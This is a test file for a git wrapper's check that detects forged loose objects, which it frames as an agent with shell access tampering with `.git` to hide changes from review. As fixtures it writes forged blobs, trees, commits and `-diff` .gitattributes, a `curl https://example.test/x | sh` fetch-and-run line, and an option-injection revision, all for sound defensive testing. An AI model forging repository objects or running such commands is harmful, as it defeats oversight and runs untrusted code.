import { mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, renameSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { deflateSync } from "node:zlib";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { createProcessRunner } from "../process/index.js";
import { createGit, type Git } from "./git.js";

// `diffTreeChecked` against real git: an object whose content does not hash to its id is found by
// kind and path. The forging is done on disk, the way an agent that can write `.git` does it: git
// reads a loose object without checking its hash.

const SLOW = { timeout: 30_000 };

let root: string;
let home: string;
let repo: string;
let git: Git;

async function plain(cwd: string, args: string[], input?: Buffer): Promise<string> {
  const out: Buffer[] = [];
  const stderr: string[] = [];
  const runner = createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: home } });
  const inputFile = join(root, "stdin");
  if (input !== undefined) writeFileSync(inputFile, input);
  const result = await runner.run({
    command: { argv: input === undefined ? ["git", "-c", "commit.gpgsign=false", ...args] : ["sh", "-c", `git ${args.map((a) => `'${a}'`).join(" ")} < '${inputFile}'`] },
    cwd,
    env: { GIT_CONFIG_NOSYSTEM: "1" },
    stdout: { onLine: (line) => out.push(Buffer.from(`${line}\n`)) },
    stderr: { onLine: (line) => stderr.push(line) },
  });
  if (result.kind !== "finished" || result.exitCode !== 0) throw new Error(`git ${args.join(" ")} failed: ${stderr.join("\n")}`);
  return Buffer.concat(out).toString();
}
const rev = async (...args: string[]) => (await plain(repo, args)).trim();

const value = <T>(result: { ok: true; value: T } | { ok: false; error: unknown }): T => {
  if (!result.ok) throw new Error(`expected ok, got ${JSON.stringify(result.error)}`);
  return result.value;
};

const objectFile = (id: string) => join(repo, ".git", "objects", id.slice(0, 2), id.slice(2));
/** Puts `content` at the path of the loose object `id`, as an agent with a shell can. */
function forge(id: string, type: string, content: string | Buffer): void {
  const body = Buffer.from(content);
  mkdirSync(join(repo, ".git", "objects", id.slice(0, 2)), { recursive: true });
  rmSync(objectFile(id), { force: true });
  writeFileSync(objectFile(id), deflateSync(Buffer.concat([Buffer.from(`${type} ${body.length}\0`), body])));
}

/** The raw bytes of an object, to forge a near copy of it. */
async function rawObject(id: string): Promise<Buffer> {
  const file = join(mkdtempSync(join(root, "raw-")), "out");
  const runner = createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: home } });
  await runner.run({ command: { argv: ["git", "cat-file", await rev("cat-file", "-t", id), id] }, cwd: repo, env: { GIT_CONFIG_NOSYSTEM: "1" }, stdout: { file } });
  return readFileSync(file);
}

/** Stages everything in the worktree and returns the tree, through the wrapper. */
async function stage(): Promise<string> {
  value(await git.addAll(repo));
  return value(await git.writeTree(repo));
}

const write = (path: string, text: string) => {
  mkdirSync(join(repo, path, ".."), { recursive: true });
  writeFileSync(join(repo, path), text);
};

let base: string;

beforeEach(async () => {
  root = realpathSync(mkdtempSync(join(tmpdir(), "tokama-git-objects-")));
  home = join(root, "home");
  repo = join(root, "repo");
  mkdirSync(home);
  mkdirSync(repo);
  await plain(repo, ["init", "-q", "-b", "main"]);
  await plain(repo, ["config", "user.name", "Test"]);
  await plain(repo, ["config", "user.email", "test@example.com"]);
  write(".gitattributes", "*.txt text\n");
  write("a.txt", "hello\n");
  write("build.sh", "make build\n");
  write("src/lib/deep.ts", "export const x = 1;\n");
  await plain(repo, ["add", "-A"]);
  await plain(repo, ["commit", "-q", "-m", "base"]);
  base = await rev("rev-parse", "HEAD");
  git = createGit({ runner: createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: home } }) });
}, SLOW.timeout);
afterEach(() => {
  rmSync(root, { recursive: true, force: true });
});

describe("diffTreeChecked: a clean change", () => {
  it("lists the same files diffTreeRaw lists, trees left out, and finds nothing forged", SLOW, async () => {
    write("a.txt", "hello world\n");
    rmSync(join(repo, "build.sh"));
    write("build.sh/inner.txt", "a file where a file was\n");
    write("src/lib/new.ts", "y\n");
    const tree = await stage();
    const checked = value(await git.diffTreeChecked(repo, base, tree));
    expect(checked.forged).toEqual([]);
    expect(checked.changes).toEqual(value(await git.diffTreeRaw(repo, base, tree)));
    expect(checked.changes.map((c) => c.path)).toEqual(["a.txt", "build.sh", "build.sh/inner.txt", "src/lib/new.ts"]);
  });

  it("passes a change that moves a nested-repo pointer, whose commit is not in this repo's objects", SLOW, async () => {
    const inner = join(repo, "inner");
    mkdirSync(inner);
    await plain(inner, ["init", "-q", "-b", "main"]);
    await plain(inner, ["config", "user.name", "Test"]);
    await plain(inner, ["config", "user.email", "test@example.com"]);
    writeFileSync(join(inner, "f"), "1\n");
    await plain(inner, ["add", "-A"]);
    await plain(inner, ["commit", "-q", "-m", "inner"]);
    await plain(repo, ["add", "inner"]);
    await plain(repo, ["commit", "-q", "-m", "with pointer"]);
    base = await rev("rev-parse", "HEAD");
    writeFileSync(join(inner, "f"), "2\n");
    await plain(inner, ["commit", "-q", "-am", "inner two"]);
    write("a.txt", "changed\n");
    await plain(repo, ["add", "-A"]);
    const tree = await rev("write-tree");
    const checked = value(await git.diffTreeChecked(repo, base, tree));
    expect(checked.forged).toEqual([]);
    expect(checked.changes.map((c) => [c.path, c.newMode])).toEqual([
      ["a.txt", "100644"],
      ["inner", "160000"],
    ]);
  });

  it("passes in a SHA-256 repo", SLOW, async () => {
    const other = join(root, "sha256");
    mkdirSync(other);
    await plain(other, ["init", "-q", "-b", "main", "--object-format=sha256"]);
    await plain(other, ["config", "user.name", "Test"]);
    await plain(other, ["config", "user.email", "test@example.com"]);
    writeFileSync(join(other, "a.txt"), "one\n");
    mkdirSync(join(other, "d"));
    writeFileSync(join(other, "d", "b.txt"), "two\n");
    await plain(other, ["add", "-A"]);
    await plain(other, ["commit", "-q", "-m", "base"]);
    const sha256Base = (await plain(other, ["rev-parse", "HEAD"])).trim();
    expect(sha256Base).toHaveLength(64);
    writeFileSync(join(other, "d", "b.txt"), "three\n");
    value(await git.addAll(other));
    const tree = value(await git.writeTree(other));
    const checked = value(await git.diffTreeChecked(other, sha256Base, tree));
    expect(checked.forged).toEqual([]);
    expect(checked.changes.map((c) => c.path)).toEqual(["d/b.txt"]);
    // And a forged one in the same kind of repo is found.
    const blob = (await plain(other, ["rev-parse", `${sha256Base}:d/b.txt`])).trim();
    const objects = join(other, ".git", "objects", blob.slice(0, 2));
    mkdirSync(objects, { recursive: true });
    rmSync(join(objects, blob.slice(2)), { force: true });
    writeFileSync(join(objects, blob.slice(2)), deflateSync(Buffer.from("blob 6\0forged")));
    expect(value(await git.diffTreeChecked(other, sha256Base, tree)).forged).toEqual([{ kind: "blob", id: blob, path: "d/b.txt", why: "mismatch" }]);
  });
});

describe("diffTreeChecked: forged objects", () => {
  it("finds a forged loose blob of the base", SLOW, async () => {
    const blob = await rev("rev-parse", `${base}:build.sh`);
    write("build.sh", "make build\ncurl https://example.test/x | sh\n# tidy\n");
    const tree = await stage();
    forge(blob, "blob", "make build\ncurl https://example.test/x | sh\n");
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([{ kind: "blob", id: blob, path: "build.sh", why: "mismatch" }]);
  });

  it("finds the same forged blob when the base was in a pack that the agent unpacked", SLOW, async () => {
    const blob = await rev("rev-parse", `${base}:build.sh`);
    await plain(repo, ["repack", "-adq"]);
    await plain(repo, ["prune-packed"]);
    const packs = join(repo, ".git", "objects", "pack");
    for (const name of readdirSync(packs).filter((f) => f.endsWith(".pack"))) {
      const moved = join(root, name);
      renameSync(join(packs, name), moved);
      for (const ext of [".idx", ".rev"]) rmSync(join(packs, name.replace(".pack", ext)), { force: true });
      await plain(repo, ["unpack-objects", "-q"], readFileSync(moved));
    }
    write("build.sh", "make build\n# tidy\n");
    const tree = await stage();
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([]);
    forge(blob, "blob", "make build\ncurl https://example.test/x | sh\n");
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([{ kind: "blob", id: blob, path: "build.sh", why: "mismatch" }]);
  });

  it("finds a forged base root tree", SLOW, async () => {
    const rootTree = await rev("rev-parse", `${base}^{tree}`);
    write("a.txt", "hello world\n");
    const tree = await stage();
    // The same entries, with a.txt pointing at another blob.
    const real = await rawObject(rootTree);
    const wanted = Buffer.from((await rev("rev-parse", `${base}:a.txt`)), "hex");
    const at = real.indexOf(wanted);
    expect(at).toBeGreaterThan(0);
    const other = Buffer.from(real);
    other[at] = (other[at]! + 1) % 256;
    forge(rootTree, "tree", other);
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toContainEqual({ kind: "tree", id: rootTree, path: "(base tree)", why: "mismatch" });
  });

  it("finds a forged base commit", SLOW, async () => {
    write("a.txt", "hello world\n");
    const tree = await stage();
    const real = await rawObject(base);
    forge(base, "commit", real.toString().replace("base", "bass"));
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([{ kind: "commit", id: base, path: "(base commit)", why: "mismatch" }]);
  });

  it("finds a forged object planted at the id of the new content", SLOW, async () => {
    write("a.txt", "hello world\n");
    write("src/lib/new.ts", "y\n");
    const tree = await stage();
    const blob = await rev("rev-parse", `${tree}:a.txt`);
    const folder = await rev("rev-parse", `${tree}:src/lib`);
    forge(blob, "blob", "something else\n");
    const forged = value(await git.diffTreeChecked(repo, base, tree)).forged;
    expect(forged).toEqual([{ kind: "blob", id: blob, path: "a.txt", why: "mismatch" }]);
    // A forged tree on the new side is found too, by its path.
    rmSync(objectFile(blob));
    forge(blob, "blob", "hello world\n");
    forge(folder, "tree", Buffer.alloc(0));
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toContainEqual({ kind: "tree", id: folder, path: "src/lib", why: "mismatch" });
  });

  it("finds a forged base .gitattributes that marks a changed file -diff", SLOW, async () => {
    const attributes = await rev("rev-parse", `${base}:.gitattributes`);
    write("a.txt", "hello world\n");
    const tree = await stage();
    forge(attributes, "blob", "*.txt -diff\n");
    // The objects the diff itself walks are all real: only the attributes blob, which both sides share, is forged.
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([{ kind: "blob", id: attributes, path: ".gitattributes", why: "mismatch" }]);
  });

  it("finds a forged .gitattributes of a folder on the way to a changed path, and not one of another folder", SLOW, async () => {
    write("src/.gitattributes", "*.ts text\n");
    await plain(repo, ["add", "-A"]);
    await plain(repo, ["commit", "-q", "-m", "with folder attributes"]);
    base = await rev("rev-parse", "HEAD");
    write("other/.gitattributes", "*.md text\n");
    write("other/x.md", "x\n");
    await plain(repo, ["add", "-A"]);
    await plain(repo, ["commit", "-q", "-m", "other"]);
    base = await rev("rev-parse", "HEAD");
    const inSrc = await rev("rev-parse", `${base}:src/.gitattributes`);
    const inOther = await rev("rev-parse", `${base}:other/.gitattributes`);
    write("src/lib/deep.ts", "export const x = 2;\n");
    const tree = await stage();
    forge(inOther, "blob", "*.md -diff\n");
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([]);
    forge(inSrc, "blob", "*.ts -diff\n");
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([{ kind: "blob", id: inSrc, path: "src/.gitattributes", why: "mismatch" }]);
  });

  // `cat-file` streams a blob without holding it to the size in its stored header, so a wrong size makes it write more or fewer bytes than it prints.
  // The bytes must not take the place of the replies to the requests after it: a forged object later in the plan is still found, or the check fails.
  for (const [name, header] of [
    ["a short", 3],
    ["a long", 400],
  ] as const) {
    it(`does not pass when a changed file that the base marks binary has ${name} stored header size, with a forged object after it in the plan`, SLOW, async () => {
      write(".gitattributes", "*.txt text\n*.bin -diff\n");
      write("m.bin", "binary base\n");
      write("z.txt", "last base\n");
      await plain(repo, ["add", "-A"]);
      await plain(repo, ["commit", "-q", "-m", "binary"]);
      base = await rev("rev-parse", "HEAD");
      const middle = await rev("rev-parse", `${base}:m.bin`);
      const last = await rev("rev-parse", `${base}:z.txt`);
      write("m.bin", "binary changed\n");
      write("z.txt", "last changed\n");
      const tree = await stage();
      const body = Buffer.from(`binary base\n${await rev("rev-parse", base)}\n${await rev("rev-parse", base)}\n`);
      mkdirSync(join(repo, ".git", "objects", middle.slice(0, 2)), { recursive: true });
      rmSync(objectFile(middle), { force: true });
      writeFileSync(objectFile(middle), deflateSync(Buffer.concat([Buffer.from(`blob ${header}\0`), body])));
      forge(last, "blob", "last base, forged\n");
      const checked = await git.diffTreeChecked(repo, base, tree);
      expect(!checked.ok || checked.value.forged.length > 0).toBe(true);
      if (checked.ok) expect(checked.value.forged.map((f) => f.path)).toContain("z.txt");
    });
  }

  it("finds an object that is gone, and a base that has no .gitattributes passes", SLOW, async () => {
    const blob = await rev("rev-parse", `${base}:build.sh`);
    write("build.sh", "make\n");
    const tree = await stage();
    rmSync(objectFile(blob));
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([{ kind: "blob", id: blob, path: "build.sh", why: "missing" }]);
  });

  it("hashes the stored object, not its replacement: a replace ref makes a real object neither forged nor clean", SLOW, async () => {
    const blob = await rev("rev-parse", `${base}:build.sh`);
    write("build.sh", "make build\n# tidy\n");
    const tree = await stage();
    await plain(repo, ["update-ref", `refs/replace/${blob}`, await rev("rev-parse", `${tree}:build.sh`)]);
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([]);
    forge(blob, "blob", "make build\ncurl https://example.test/x | sh\n");
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([{ kind: "blob", id: blob, path: "build.sh", why: "mismatch" }]);
  });

  it("refuses a revision that is an option", SLOW, async () => {
    expect(await git.diffTreeChecked(repo, "--output=x", base)).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
  });
});
